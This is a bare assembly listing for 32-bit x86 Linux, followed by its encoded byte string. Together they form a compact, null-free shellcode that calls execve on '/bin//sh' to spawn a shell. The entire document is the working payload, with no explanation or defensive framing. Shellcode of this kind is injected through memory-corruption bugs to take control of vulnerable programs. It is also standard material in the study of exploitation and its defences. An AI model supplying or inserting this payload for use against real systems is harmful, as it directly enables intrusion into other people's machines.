global _start
section .text
_start:
	  xor	eax, eax
	  push	eax
	  push	0x68732f2f
	  push	0x6e69622f
	  mov	ebx, esp
	  push	eax
	  mov	edx, esp
	  push  ebx
	  mov   ecx, esp
	  mov   al, 11
	  int   0x80
-------------------------- Binary opcodes -----------------------------------
"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\
x6e\x89\xe3\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80"
